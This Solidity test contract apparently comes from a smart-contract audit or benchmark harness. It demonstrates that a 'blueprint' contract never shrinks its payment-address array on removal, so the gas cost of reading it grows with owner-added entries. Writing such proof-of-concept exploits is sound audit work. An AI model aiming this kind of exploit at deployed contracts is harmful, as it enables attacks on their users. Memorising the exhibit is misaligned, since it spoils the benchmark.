// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L03_r3 is ExhibitHarness {
    uint256 private addrCounter;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("broken_invariant", 1);

        // Setup: owner registers a payment token (normal operation)
        address payToken = address(0xBEEF);
        blueprint.addPaymentAddress(payToken);

        uint256 len1 = blueprint.getPaymentAddresses().length;
        uint256 gas1 = _measureGas();

        // Add more payment addresses (normal owner operation over time)
        _addManyPaymentAddresses(20);
        uint256 len2 = blueprint.getPaymentAddresses().length;
        uint256 gas2 = _measureGas();

        // Remove the original token - array should not shrink
        blueprint.removePaymentAddress(payToken);
        uint256 len3 = blueprint.getPaymentAddresses().length;

        // Invariant broken: array grows monotonically, remove doesn't shrink,
        // and gas cost of getPaymentAddresses grows with array length.
        assertGt(len2, len1, "array should grow");
        assertEq(len3, len2, "remove should not shrink array");
        assertGt(gas2, gas1, "gas should grow with array length");
    }

    function _measureGas() private returns (uint256) {
        uint256 g = gasleft();
        blueprint.getPaymentAddresses();
        return g - gasleft();
    }

    function _addManyPaymentAddresses(uint256 count) private {
        for (uint256 i = 0; i < count; i++) {
            blueprint.addPaymentAddress(address(uint160(0x10000 + addrCounter)));
            addrCounter++;
        }
    }
}
